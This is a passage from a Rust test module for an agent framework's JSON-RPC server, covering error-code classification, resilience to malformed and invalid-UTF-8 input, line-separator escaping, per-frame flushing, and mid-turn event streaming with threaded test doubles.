    /// `MethodNotFound`, structurally, via `Request::is_known_method`. The tripwire this test
    /// guards is answering `-32000 NotYetServed` instead — the code this build uses for a
    /// method that IS in the protocol but this build doesn't serve yet (`turn/compact`, e.g.)
    /// — which would falsely promise a later build serves `log/export` again (server-crate.md
    /// §5.6; gateway-crate.md §9.3, §12(f)).
    #[test]
    fn deleted_log_export_answers_method_not_found_not_not_yet_served() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str(
            "{\"jsonrpc\":\"2.0\",\"id\":3,\"method\":\"log/export\",\
             \"params\":{\"session\":\"s1\",\"path\":\"/tmp/out.jsonl\"}}\n",
        );

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 1);
        let resp = response_of(&messages[0]);
        assert_eq!(resp.id, Some(RequestId::Number(3)));
        match &resp.outcome {
            Outcome::Error(e) => assert_eq!(
                e.code,
                hephaestus_protocol::codes::METHOD_NOT_FOUND,
                "log/export must answer MethodNotFound (-32601), not NotYetServed (-32000) — \
                 the latter would falsely promise a later build serves it"
            ),
            other => panic!("expected MethodNotFound, got {other:?}"),
        }
    }

    /// FIX 2 (reviewer, reproduced live): a line with invalid UTF-8 must not kill the session —
    /// `read_line` would return `Err(InvalidData)` and propagate through `serve`'s `?`, which
    /// contradicts the module's own "one bad line must not kill the session" invariant. Feeds
    /// [valid, invalid-UTF-8, valid]: the middle line must degrade to a `-32700` frame, and the
    /// third line must still be answered.
    #[test]
    fn invalid_utf8_line_does_not_kill_the_session() {
        let mut server = test_server();
        let mut input = initialize_line(1).into_bytes();
        input.extend_from_slice(b"\xff\xfe not valid utf-8 \xff\n");
        input.extend_from_slice(create_session_line(2).as_bytes());

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 3, "unexpected message count: {messages:?}");
        match &response_of(&messages[0]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("expected Initialized, got {other:?}"),
        }
        match &response_of(&messages[1]).outcome {
            Outcome::Error(e) => assert_eq!(e.code, hephaestus_protocol::codes::PARSE_ERROR),
            other => panic!("expected a parse error for the invalid-UTF-8 line, got {other:?}"),
        }
        match &response_of(&messages[2]).outcome {
            Outcome::Result(Response::SessionCreated { .. }) => {}
            other => panic!("expected SessionCreated, got {other:?}"),
        }
    }

    /// FOLD-IN (a): a whitespace-only line is NDJSON filler, not a malformed frame — it must be
    /// skipped silently rather than answered with a spurious `-32700 id: null`. This deliberately
    /// changes prior behavior (a blank line used to answer an error frame).
    #[test]
    fn whitespace_only_lines_are_skipped_silently() {
        let mut server = test_server();
        let mut input = String::new();
        input.push('\n');
        input.push_str("   \n");
        input.push_str(&initialize_line(1));

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(
            messages.len(),
            1,
            "blank lines must produce no frames: {messages:?}"
        );
        match &response_of(&messages[0]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("expected Initialized, got {other:?}"),
        }
    }

    /// Test 4 (brief): U+2028/U+2029 are escaped on the wire so a JS `readline` client can't
    /// mistake them for line terminators, but the frame still parses back to an equal value —
    /// this exercises `write_message` directly, since it is the layer with the escaping
    /// responsibility (spec §10 Q6).
    #[test]
    fn line_separators_are_escaped() {
        let event = Event {
            seq: Seq(0),
            session: SessionId::new("s1"),
            at: Timestamp(0),
            body: EventBody::Surface(SurfaceEvent::UserMessage(UserMessage {
                step: StepId::new(0, 0),
                slot: 0,
                origin: UserOrigin::Human,
                content: vec![ContentBlock::text(
                    "line one\u{2028}line two\u{2029}line three",
                )],
            })),
        };
        let msg = ServerMessage::Notification(JsonRpcNotification {
            jsonrpc: JsonRpcVersion,
            notification: Notification::Event {
                session: SessionId::new("s1"),
                event,
            },
        });

        let mut output = Vec::new();
        write_message(&mut output, &msg).unwrap();

        let text = String::from_utf8(output.clone()).unwrap();
        assert!(
            !text.contains('\u{2028}') && !text.contains('\u{2029}'),
            "raw U+2028/U+2029 code points must not appear on the wire: {text:?}"
        );
        assert!(text.contains("\\u2028"), "missing escaped U+2028: {text:?}");
        assert!(text.contains("\\u2029"), "missing escaped U+2029: {text:?}");

        let trimmed = text.trim_end_matches('\n');
        let round_tripped: ServerMessage = serde_json::from_str(trimmed).unwrap();
        assert_eq!(round_tripped, msg);
    }

    /// Test 5 (brief): an empty input reaches EOF immediately and `serve` returns cleanly.
    #[test]
    fn eof_ends_the_loop_cleanly() {
        let mut server = test_server();
        let mut output = Vec::new();
        let result = serve(&mut server, Cursor::new(Vec::new()), &mut output);
        assert!(result.is_ok());
        assert!(output.is_empty());
    }

    /// The shared state behind [`SharedWriter`]/[`LineFeed`] — the server-split-plan Task 3
    /// port of the old `Rc<RefCell<Vec<u8>>>`/`Cell` doubles, which could not cross into the
    /// writer thread. `Mutex` + `Condvar` + atomics carry the same observations: what has
    /// actually landed in the sink, and how many `flush()` calls ran. The flush counter
    /// exists because `write()` alone already makes the bytes visible in the buffer (a plain
    /// `Vec`, not a buffered OS pipe), so a test that only checks the buffer would stay green
    /// even if `write_message`'s `flush()` call were deleted — the counter makes the flush
    /// itself, not just its incidental side effect, observable.
    struct SharedSink {
        buf: Mutex<Vec<u8>>,
        flushes: AtomicUsize,
        /// Signaled by every `flush` so a waiter can block until a whole frame (write +
        /// flush) has landed, instead of polling.
        flushed: Condvar,
    }

    impl SharedSink {
        fn new() -> Arc<Self> {
            Arc::new(SharedSink {
                buf: Mutex::new(Vec::new()),
                flushes: AtomicUsize::new(0),
                flushed: Condvar::new(),
            })
        }

        fn contents(&self) -> Vec<u8> {
            self.buf.lock().unwrap().clone()
        }

        /// Blocks until at least `n` flushed frames have landed — how a test observes the
        /// WRITER THREAD's progress from another thread without racing it. Panics loudly
        /// after 10 s rather than hanging the suite.
        fn wait_for_flushes(&self, n: usize) {
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
            let mut buf = self.buf.lock().unwrap();
            while self.flushes.load(Ordering::SeqCst) < n {
                let remaining = deadline
                    .checked_duration_since(std::time::Instant::now())
                    .unwrap_or_else(|| {
                        panic!(
                            "timed out waiting for {n} flushed frame(s); got {} with {:?}",
                            self.flushes.load(Ordering::SeqCst),
                            String::from_utf8_lossy(&buf),
                        )
                    });
                let (guard, _timeout) = self.flushed.wait_timeout(buf, remaining).unwrap();
                buf = guard;
            }
        }

        /// Blocks until the sink's contents contain `needle` — how the streaming-inversion
        /// test's provider observes, FROM INSIDE the running turn, that an earlier frame has
        /// already been written to `W`. Panics loudly after 10 s rather than hanging.
        fn wait_for_substring(&self, needle: &str) {
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
            let mut buf = self.buf.lock().unwrap();
            while !String::from_utf8_lossy(&buf).contains(needle) {
                let remaining = deadline
                    .checked_duration_since(std::time::Instant::now())
                    .unwrap_or_else(|| {
                        panic!(
                            "timed out waiting for {needle:?} in the sink; contents: {:?}",
                            String::from_utf8_lossy(&buf),
                        )
                    });
                let (guard, _timeout) = self.flushed.wait_timeout(buf, remaining).unwrap();
                buf = guard;
            }
        }
    }

    /// The `Write` half handed to `serve` — moved INTO the writer thread (hence `Arc`, not
    /// `Rc`), appending into the shared sink and counting flushes.
    struct SharedWriter(Arc<SharedSink>);

    impl Write for SharedWriter {
        fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
            self.0.buf.lock().unwrap().extend_from_slice(buf);
            Ok(buf.len())
        }
        fn flush(&mut self) -> std::io::Result<()> {
            self.0.flushes.fetch_add(1, Ordering::SeqCst);
            self.0.flushed.notify_all();
            Ok(())
        }
    }

    /// A `BufRead` test double that serves one line per `fill_buf`/`consume` round trip
    /// (never batching multiple lines into one `fill_buf`, unlike `BufReader` over a real
    /// `Read`), so the test can observe what has already reached the sink in between two
    /// lines being consumed by `serve`'s loop. Under the writer thread the old mid-loop
    /// *assertion* became a mid-loop *wait*: dispatch no longer performs the write itself, so
    /// "line 1's frame lands before line 2 is dispatched" is now the writer thread's
    /// per-frame flush behavior, observed by blocking here until it happens.
    struct LineFeed {
        lines: Vec<Vec<u8>>,
        pos: usize,
        offset: usize,
        sink: Arc<SharedSink>,
        checked_after_first: Arc<AtomicBool>,
    }

    impl std::io::Read for LineFeed {
        fn read(&mut self, _buf: &mut [u8]) -> std::io::Result<usize> {
            unreachable!("read_line only calls fill_buf/consume on a manual BufRead impl")
        }
    }

    impl BufRead for LineFeed {
        fn fill_buf(&mut self) -> std::io::Result<&[u8]> {
            if self.pos == 1 && !self.checked_after_first.load(Ordering::SeqCst) {
                // The writer thread must flush message 1 as its own frame — without waiting
                // for message 2, EOF, or the channel closing (spec §6.4.3: flush per frame,
                // not per batch). `wait_for_flushes` panics after its deadline, so a writer
                // that batches until shutdown fails this test loudly.
                self.sink.wait_for_flushes(1);
                assert!(
                    !self.sink.contents().is_empty(),
                    "message 1 must be in the sink once its flush is observed"
                );
                self.checked_after_first.store(true, Ordering::SeqCst);
            }
            if self.pos >= self.lines.len() {
                return Ok(&[]);
            }
            Ok(&self.lines[self.pos][self.offset..])
        }

        fn consume(&mut self, amt: usize) {
            // `read_until`'s std algorithm calls `consume(0)` once more at EOF, after
            // `fill_buf` has already returned an empty slice for `pos >= lines.len()` — a
            // no-op guard here, not an off-by-one in the line bookkeeping above.
            if self.pos >= self.lines.len() {
                return;
            }
            self.offset += amt;
            if self.offset >= self.lines[self.pos].len() {
                self.pos += 1;
                self.offset = 0;
            }
        }
    }

    /// Test 6 (brief; re-ruled by spec §6.4.3, server-split-plan Task 3): a message is fully
    /// written and flushed by the WRITER THREAD without waiting for the next line, EOF, or
    /// shutdown — per frame, not per batch. The reader double blocks before serving line 2
    /// until frame 1's flush is observed, so a writer that batches hangs the wait and fails
    /// its loud deadline.
    #[test]
    fn output_is_flushed_per_message() {
        let mut server = test_server();
        let sink = SharedSink::new();
        let checked = Arc::new(AtomicBool::new(false));

        let reader = LineFeed {
            lines: vec![
                initialize_line(1).into_bytes(),
                create_session_line(2).into_bytes(),
            ],
            pos: 0,
            offset: 0,
            sink: Arc::clone(&sink),
            checked_after_first: Arc::clone(&checked),
        };
        let writer = SharedWriter(Arc::clone(&sink));

        serve(&mut server, reader, writer).unwrap();

        assert!(
            checked.load(Ordering::SeqCst),
            "the mid-loop wait in LineFeed::fill_buf never ran"
        );
        assert_eq!(parse_output(&sink.contents()).len(), 2);
        assert_eq!(
            sink.flushes.load(Ordering::SeqCst),
            2,
            "each of the 2 messages should have triggered its own flush"
        );
    }

    /// `read_message` in isolation: the public half of `parse_line`, exercised directly rather
    /// than only through `serve`'s loop.
    #[test]
    fn read_message_parses_a_valid_line() {
        let text = initialize_line(1);
        let parsed = read_message(text.trim_end_matches('\n')).unwrap();
        assert_eq!(parsed.id, Some(RequestId::Number(1)));
    }

    #[test]
    fn read_message_reports_parse_error_for_non_json() {
        let err = read_message("not json").unwrap_err();
        assert_eq!(err.code, hephaestus_protocol::codes::PARSE_ERROR);
    }

    /// Amendment 71cfefe, test `classification_is_structural` (spec §6.3): table-driven over
    /// every classification outcome, decided by structure alone — never by matching serde's
    /// `Display` text. The last case (`-32602`, a known method whose params fail to decode) is
    /// the load-bearing one: against the pre-amendment code it was UNREACHABLE — every
    /// bad-params case on a known method got misfiled as `-32600` because the only way that
    /// code told "unknown method" from "bad nested value" apart was string-matching serde's
    /// "unknown variant ..." message, and a *type* mismatch (`"cwd":42`) never produces that
    /// message at all, so it fell through to the generic `-32600` arm.
    #[test]
    fn classification_is_structural() {
        struct Case {
            label: &'static str,
            line: &'static [u8],
            expected_code: i32,
        }

        let cases = [
            Case {
                label: "non-UTF-8 bytes",
                line: b"\xff\xfe not valid utf-8 \xff\n",
                expected_code: hephaestus_protocol::codes::PARSE_ERROR,
            },
            Case {
                label: "syntactically invalid JSON",
                line: b"{oops\n",
                expected_code: hephaestus_protocol::codes::PARSE_ERROR,
            },
            Case {
                label: "valid JSON object, no `method` field",
                line: b"{\"jsonrpc\":\"2.0\",\"id\":1}\n",
                expected_code: hephaestus_protocol::codes::INVALID_REQUEST,
            },
            Case {
                label: "valid JSON array (a batch, rejected per spec §5.1)",
                line: b"[{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"initialize\",\"params\":{}},\
                        {\"jsonrpc\":\"2.0\",\"id\":2,\"method\":\"initialize\",\"params\":{}}]\n",
                expected_code: hephaestus_protocol::codes::INVALID_REQUEST,
            },
            Case {
                label: "jsonrpc present but not \"2.0\" (Task 1b)",
                line: b"{\"jsonrpc\":\"1.0\",\"id\":1,\"method\":\"session/list\",\
                        \"params\":{\"limit\":10,\"cwd\":null}}\n",
                expected_code: hephaestus_protocol::codes::INVALID_REQUEST,
            },
            Case {
                label: "jsonrpc field absent (Task 1b)",
                line: b"{\"id\":1,\"method\":\"session/list\",\"params\":{\"limit\":10,\"cwd\":null}}\n",
                expected_code: hephaestus_protocol::codes::INVALID_REQUEST,
            },
            Case {
                label: "method present but not in Request::METHODS",
                line: b"{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"nope\",\"params\":{}}\n",
                expected_code: hephaestus_protocol::codes::METHOD_NOT_FOUND,
            },
            Case {
                label: "known method, params fail to decode — previously unreachable",
                line: b"{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"session/create\",\
                        \"params\":{\"cwd\":42}}\n",
                expected_code: hephaestus_protocol::codes::INVALID_PARAMS,
            },
        ];

        for case in cases {
            let mut server = test_server();
            let mut output = Vec::new();
            serve(&mut server, Cursor::new(case.line.to_vec()), &mut output).unwrap();
            let messages = parse_output(&output);
            assert_eq!(
                messages.len(),
                1,
                "case {:?}: expected exactly one frame",
                case.label
            );
            match &response_of(&messages[0]).outcome {
                Outcome::Error(e) => assert_eq!(
                    e.code, case.expected_code,
                    "case {:?}: wrong code (got message {:?})",
                    case.label, e.message
                ),
                other => panic!("case {:?}: expected an error, got {other:?}", case.label),
            }
        }
    }

    /// Task 1b test 1: a well-formed, known-method line whose `jsonrpc` is `"1.0"` answers
    /// `-32600`, NOT `-32602`. Against the pre-ruling code this line reached the full decode
    /// (method known, params fine) and failed only on `JsonRpcVersion`, answering `-32602` even
    /// though the params were never the problem — the envelope version was.
    #[test]
    fn bad_jsonrpc_version_is_invalid_request() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str(
            "{\"jsonrpc\":\"1.0\",\"id\":1,\"method\":\"session/list\",\
             \"params\":{\"limit\":10,\"cwd\":null}}\n",
        );

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 1);
        match &response_of(&messages[0]).outcome {
            Outcome::Error(e) => {
                assert_eq!(e.code, hephaestus_protocol::codes::INVALID_REQUEST);
                assert_ne!(
                    e.code,
                    hephaestus_protocol::codes::INVALID_PARAMS,
                    "must not fall through to the full decode and fail on JsonRpcVersion"
                );
            }
            other => panic!("expected an invalid-request error, got {other:?}"),
        }
    }

    /// Task 1b test 2: the same line with the `jsonrpc` key removed entirely answers `-32600`.
    #[test]
    fn missing_jsonrpc_is_invalid_request() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str(
            "{\"id\":1,\"method\":\"session/list\",\"params\":{\"limit\":10,\"cwd\":null}}\n",
        );

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 1);
        match &response_of(&messages[0]).outcome {
            Outcome::Error(e) => assert_eq!(e.code, hephaestus_protocol::codes::INVALID_REQUEST),
            other => panic!("expected an invalid-request error, got {other:?}"),
        }
    }

    // ---- Server-split-plan Tasks 3 + 4: the streaming inversion ----

    /// A scripted delta provider for [`turn_events_stream_mid_turn_after_the_acceptance_response`]:
    /// its `stream()` — called INSIDE `Agent::run_turn`, inside `handle_emit` — first BLOCKS
    /// until the shared sink already holds the step-0 prelude `UserMessage` frame, then
    /// yields two `Delta`s before finishing. The wait is the Task 3 proof (a frame emitted
    /// while dispatch is still inside `handle_emit` reaches `W` before `handle_emit`
    /// returns); the deltas are the Task 4 proof (spec §6.4.2: they land between
    /// `TurnStarted` and `TurnEnded` on the wire, not after the turn).
    struct BlockingDeltaProvider {
        sink: Arc<SharedSink>,
        saw_prelude_mid_turn: Arc<AtomicBool>,
    }

    impl hephaestus_core::Provider for BlockingDeltaProvider {
        fn name(&self) -> &str {
            "blocking-delta"
        }

        fn shape(
            &self,
            _ctx: &hephaestus_events::ModelContext,
            _params: &hephaestus_core::RequestParams,
            _blobs: &dyn hephaestus_events::BlobSource,
        ) -> Result<hephaestus_core::ShapedRequest, hephaestus_core::ProviderError> {
            Ok(hephaestus_core::ShapedRequest {
                body: serde_json::json!({}),
                witness: hephaestus_core::PrefixWitness {
                    provider: "blocking-delta".to_string(),
                    model: "blocking-delta".to_string(),
                    system_digest: 0,
                    tools_digest: 0,
                    params_digest: 0,
                    message_digests: vec![],
                },
                diagnostics: hephaestus_core::ShapingDiagnostics::default(),
            })
        }

        fn stream<'a>(
            &'a self,
            _request: &hephaestus_core::ShapedRequest,
        ) -> Result<hephaestus_core::ProviderStream<'a>, hephaestus_core::ProviderError> {
            // The turn is running RIGHT NOW (this call sits inside `run_turn`, inside
            // `handle_emit`), and the step-0 prelude echo must ALREADY be on the wire
            // (spec §6.4.2's append-time flush + §6.4.3's writer thread). Under the old
            // post-turn drain this wait would deadlock and hit its loud 10 s panic: nothing
            // could reach `W` until the very turn blocked here returned.
            self.sink.wait_for_substring("\"type\":\"user_message\"");
            self.saw_prelude_mid_turn.store(true, Ordering::SeqCst);

            let usage = Some(hephaestus_core::Usage {
                input: 1,
                output: 1,
                cache_read: 0,
                cache_write: 0,
            });
            let script: Vec<
                Result<hephaestus_core::ProviderEvent, hephaestus_core::ProviderError>,
            > = vec![
                Ok(hephaestus_core::ProviderEvent::Delta {
                    block: 0,
                    delta: hephaestus_events::Delta::Text {
                        text: "str".to_string(),
                    },
                }),
                Ok(hephaestus_core::ProviderEvent::Delta {
                    block: 0,
                    delta: hephaestus_events::Delta::Text {
                        text: "eam".to_string(),
                    },
                }),
                Ok(hephaestus_core::ProviderEvent::BlockFinished {
                    block: 0,
                    content: ContentBlock::text("stream"),
                }),
                Ok(hephaestus_core::ProviderEvent::Finished {
                    stop_reason: hephaestus_events::StopReason::EndTurn,
                    usage,
                    cache: hephaestus_core::CacheObservation {
                        hit: false,
                        unreported: false,
                    },
                }),
            ];
            Ok(Box::new(script.into_iter()))
        }
    }

    /// `AgentIngredients` wiring [`BlockingDeltaProvider`] with the served path's real
    /// policy/approver — the same shape as `EchoIngredients`, plus the shared sink.
    struct StreamingIngredients {
        sink: Arc<SharedSink>,
        saw_prelude_mid_turn: Arc<AtomicBool>,
    }

    impl crate::dispatch::AgentIngredients for StreamingIngredients {
        #[allow(clippy::type_complexity)]
        fn build(
            &self,
            cwd: &Path,
            _model: &str,
        ) -> Result<
            (
                Vec<Box<dyn hephaestus_core::Provider>>,
                Vec<Box<dyn hephaestus_core::Tool>>,
                Box<dyn hephaestus_core::Policy>,
                Box<dyn hephaestus_core::Approver>,
                hephaestus_core::SessionConfig,
            ),
            String,
        > {
            Ok((
                vec![Box::new(BlockingDeltaProvider {
                    sink: Arc::clone(&self.sink),
                    saw_prelude_mid_turn: Arc::clone(&self.saw_prelude_mid_turn),
                })],
                hephaestus_core::catalog(),
                Box::new(hephaestus_core::AllowlistPolicy::v1()),
                Box::new(hephaestus_core::DenyingApprover),
                hephaestus_core::SessionConfig {
                    cwd: cwd.to_path_buf(),
                    params: hephaestus_core::RequestParams {
                        model: "blocking-delta".to_string(),
                        max_output_tokens: 1024,
                        temperature: None,
                        top_p: None,
                        stop_sequences: vec![],
                        reasoning_effort: None,
                    },
                    eviction_dir: cwd.join(".hephaestus-evicted"),
                    drain_mode: hephaestus_events::DrainMode::OneAtATime,
                    context_window: None,
                },
            ))
        }

        fn roster(&self) -> Vec<hephaestus_protocol::ModelProfileView> {
            vec![]
        }
    }

    /// THE streaming inversion, server-side (server-split-plan Task 4's test-first demand;
    /// Task 3's mid-`handle_emit` delivery proof rides on the provider's wait), **re-inverted
    /// again by concurrent-turns-plan.md Task 4** (its own doc, inline below, has the account):
    /// with a subscribed session, `turn/submit`'s events — the step-0 prelude `UserMessage`
    /// included — are WRITTEN to `W` AFTER the `TurnSubmitted` response now (concurrent-
    /// turns.md §4.3's acceptance-time response, reachable here for the first time now that
    /// `serve` threads), and the scripted deltas still land between `TurnStarted` and
    /// `TurnEnded`, never after the turn (spec §6.4.2, §6.4.3, unaffected by the response's own
    /// new timing). The provider blocks until the prelude is visible in the sink, so under a
    /// post-turn drain (this test's own original target, or a regression back to the inline
    /// path) this test would fail by loud timeout, never by luck. Ordering of
    /// `handle`'s collected `Vec` for the same input is pinned separately
    /// (`dispatch::tests::handle_and_handle_emit_produce_identical_frames` and
    /// `dispatch::tests::turn_events_reach_subscribers` — Global Constraint 4).
    // Review fix M4 (review-t4.md, cosmetic but load-bearing): this test's own assertion
    // (`at > turn_submitted_at` for every turn event, below) now asserts the OPPOSITE of what
    // its old name claimed — Task 4's acceptance-time response means every turn event follows
    // `TurnSubmitted`, never precedes it. The substance this test pins is unchanged (`saw_prelude`
    // still proves genuine mid-turn delivery; deltas still sit strictly between `TurnStarted`/
    // `TurnEnded`) — only the name was left stale. Was `turn_events_stream_mid_turn_before_the_
    // response`.
    #[test]
    fn turn_events_stream_mid_turn_after_the_acceptance_response() {
        let sink = SharedSink::new();
        let saw_prelude = Arc::new(AtomicBool::new(false));
        let store =
            SessionStore::open(Path::new(":memory:"), Box::new(FixedClock::new(1_000))).unwrap();
        let mut server = Server::with_ingredients(
            store,
            Box::new(StreamingIngredients {
                sink: Arc::clone(&sink),
                saw_prelude_mid_turn: Arc::clone(&saw_prelude),
            }),
            Box::new(hephaestus_core::FixedClock::new(0)),
        );

        // Round 1: handshake + create (a real cwd — `Agent::new` builds a sandbox root from
        // it). The session id comes off the wire, exactly as a client would learn it.
        let mut input = initialize_line(1);
        input.push_str(&line(
            2,
            Request::CreateSession {
                cwd: std::env::temp_dir().to_string_lossy().into_owned(),
                model: "claude".to_string(),
                parent: None,
                forked_from: None,
            },
        ));
        serve(
            &mut server,
            Cursor::new(input.into_bytes()),
            SharedWriter(Arc::clone(&sink)),
        )
        .unwrap();
        let setup_frames = parse_output(&sink.contents());
        let session = match &response_of(&setup_frames[1]).outcome {
            Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
            other => panic!("expected SessionCreated, got {other:?}"),
        };
        let setup_count = setup_frames.len();

        // Round 2: subscribe, then submit, over a second `serve` call. Fix 6 (round 3B
        // adversarial review 2026-08-28): a second `serve` call is a new logical connection, so
        // this round opens with its own fresh `initialize` too — `frames` below is sliced from
        // `setup_count` onward, and every assertion on it is either predicate-based or relative
        // (`turn_submitted_at` vs. `frames.len() - 1`, `kind_positions` vs. `turn_submitted_at`),
        // so the extra `Initialized` frame at the front of this round does not disturb any of
        // them. The provider's wait inside the turn is what makes this fail loudly (not
        // flakily) if streaming regresses to the post-turn burst.
        let mut input = initialize_line(1);
        input.push_str(&line(
            2,
            Request::Subscribe {
                session: session.clone(),
                from_seq: Seq(0),
            },
        ));
        input.push_str(&line(
            3,
            Request::SubmitTurn {
                session: session.clone(),
                content: vec![ContentBlock::text("stream please")],
                effort: None,
                skills: vec![],
            },
        ));
        // A real `std::io::pipe()`, not `Cursor` (server-collapse-plan.md Task 2's own
        // consequence): every `Server` now runs a live boundary poll from the FIRST
        // iteration of every turn, BEFORE `BlockingDeltaProvider::stream()` is ever called —
        // so a `Cursor`'s instant EOF races that very first poll and can abort the turn
        // (`ControlEvent::Disconnected`) before the provider's own wait even starts,
        // exactly the failure this test's assertion below would then (correctly) catch, but
        // for the wrong reason. The pipe's write end stays open — no EOF for the reader
        // thread to observe — until `saw_prelude_mid_turn` itself confirms the provider is
        // already past its own wait, safely inside the one step this turn takes.
        let (reader, mut writer_end) = std::io::pipe().expect("open a pipe");
        let saw_prelude_for_writer = Arc::clone(&saw_prelude);
        let sink_for_writer = Arc::clone(&sink);
        let writer_thread = std::thread::spawn(move || {
            writer_end
                .write_all(input.as_bytes())
                .expect("write the round-2 input");
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
            while !saw_prelude_for_writer.load(Ordering::SeqCst) {
                assert!(
                    std::time::Instant::now() < deadline,
                    "timed out waiting for the provider to observe the prelude mid-turn"
                );
                std::thread::sleep(std::time::Duration::from_millis(1));
            }
            // Routing debug 2 fix (2026-09-20): closing `writer_end` here (right after the
            // provider's own mid-turn wait, before the turn's remaining events — the second
            // delta, `BlockFinished`, `Finished`, `TurnEnded` — are even appended) used to race
            // `Server::handle_inbound`'s `Inbound::Disconnected{LOCAL}` arm against those very
            // appends: EOF on this pipe's read half sends `Disconnected` to the SAME dispatch
            // queue the turn thread's own `Inbound::Store(Append, _)` messages travel, and
            // review fix H1 (review-t4.md) made that arm clear `Server.local_writer` (hence
            // `notify_subscribers`'s own LOCAL fan-out — `fan_out_events`'s documented no-op
            // once torn down) the instant it is processed — "correct production behavior, not a
            // bug" per that arm's own doc and per `disconnect_mid_turn_does_not_abort_the_turn`/
            // `disconnect_while_an_approval_is_pending_ends_the_turn_promptly_not_after_30_
            // minutes` (this same file, both already adapted by the first routing-debug pass to
            // read the durable log off a fresh `Server` instead of this connection's own dead
            // stream, for the identical reason). Unlike those two, THIS test's whole point is
            // proving live mid-turn interleaving over the ONE connection's own stream, so it
            // cannot switch to a fresh-server read without losing what it tests — the fix
            // instead removes the race outright: wait for the turn's own `turn_ended` event to
            // land in `sink` (strictly after every other event this test asserts on) before
            // dropping `writer_end`, so the eager teardown this arm performs on EOF only ever
            // runs after nothing more is left to stream. `writer_end` drops at the end of the
            // closure — the real EOF signal, now sent only once the whole turn is already known
            // to be durably finished, not merely past its one blocking wait.
            sink_for_writer.wait_for_substring("\"type\":\"turn_ended\"");
        });
        serve(
            &mut server,
            std::io::BufReader::new(reader),
            SharedWriter(Arc::clone(&sink)),
        )
        .unwrap();
        writer_thread
            .join()
            .expect("the writer thread must not panic");

        assert!(
            saw_prelude.load(Ordering::SeqCst),
            "the provider must have observed the prelude UserMessage on the wire MID-TURN"
        );

        let frames = &parse_output(&sink.contents())[setup_count..];
        // concurrent-turns-plan.md Task 4 (the selector flip): frame order inverts from what
        // this test originally pinned. `turn/submit`'s response moves from completion to
        // acceptance (concurrent-turns.md §4.3, shipped by Task 3, reachable here for the first
        // time now that `serve` actually threads) — TurnSubmitted now answers FIRST, right
        // after Subscribed's own reply (and any historical replay, empty for a session with no
        // prior turn), with the turn's own live events streaming AFTER it while the turn thread
        // runs, not before. The provider's own mid-turn wait (`saw_prelude`, asserted above)
        // still proves genuine interleaving — `serve` blocks (via `dispatch_loop`'s own
        // `turns_idle()` conjunct) until the spawned turn thread's `Inbound::TurnFinished`
        // arrives, so this ONE `serve` call still captures the turn's full event stream in the
        // SAME byte buffer, just ordered the other way around the response.
        let turn_submitted_at = frames
            .iter()
            .position(|m| {
                matches!(
                    m,
                    ServerMessage::Response(r)
                        if matches!(&r.outcome, Outcome::Result(Response::TurnSubmitted { .. }))
                )
            })
            .expect("the TurnSubmitted response arrived");

        let kind_positions = |kind: &str| -> Vec<usize> {
            frames
                .iter()
                .enumerate()
                .filter_map(|(at, m)| match m {
                    ServerMessage::Notification(n) => match &n.notification {
                        Notification::Event { event, .. } if event.kind() == kind => Some(at),
                        _ => None,
                    },
                    ServerMessage::Response(_) => None,
                })
                .collect()
        };
        let turn_started = kind_positions("turn_started");
        let user_messages = kind_positions("user_message");
        let deltas = kind_positions("stream_delta");
        let turn_ended = kind_positions("turn_ended");
        assert_eq!(turn_started.len(), 1, "{frames:?}");
        assert_eq!(turn_ended.len(), 1, "{frames:?}");
        assert_eq!(deltas.len(), 2, "both scripted deltas streamed: {frames:?}");
        assert!(
            !user_messages.is_empty(),
            "the step-0 prelude echo streamed: {frames:?}"
        );
        // Task 4: every turn event now FOLLOWS the response (acceptance-time TurnSubmitted,
        // this test's own doc above) — never a post-hoc burst BEFORE it, which would mean the
        // client learned the turn was accepted only after already having seen it run. The
        // deltas still sit strictly between TurnStarted and TurnEnded — mid-turn, not an
        // after-the-fact burst — checked separately just below.
        for &at in turn_started
            .iter()
            .chain(&user_messages)
            .chain(&deltas)
            .chain(&turn_ended)
        {
            assert!(at > turn_submitted_at, "{frames:?}");
        }
        for &at in &deltas {
            assert!(
                turn_started[0] < at && at < turn_ended[0],
                "deltas arrive between TurnStarted and TurnEnded: {frames:?}"
            );
        }
        for &at in &user_messages {
            assert!(
                turn_started[0] < at && at < turn_ended[0],
                "the prelude echo arrives inside the turn: {frames:?}"
            );
        }
    }

    // ---- Server-split-plan Tasks 5, 7, 8: control frames over real pipes ----

    use hephaestus_events::{
        ApprovalDecision, DrainMode, JournalEvent, SteerChannel, ToolCallId, ToolCallRef,
        TurnEndReason,
    };
    use hephaestus_protocol::{ApprovalId, ErrorData};

    /// A one-shot gate: `open` releases every current and future `wait_open`. The transport
    /// control tests use it to hold a scripted provider's step INSIDE a running turn until an
    /// externally observable fact is true (reader EOF, feed quiescence), making "the control
    /// frame is in the inbox before the boundary poll" a proven precondition instead of a
    /// race.
    struct TestGate {
        state: Mutex<bool>,
        cv: Condvar,
    }

    impl TestGate {
        fn new() -> Arc<Self> {
            Arc::new(TestGate {
                state: Mutex::new(false),
                cv: Condvar::new(),
            })
        }

        fn open(&self) {
            *self.state.lock().unwrap() = true;
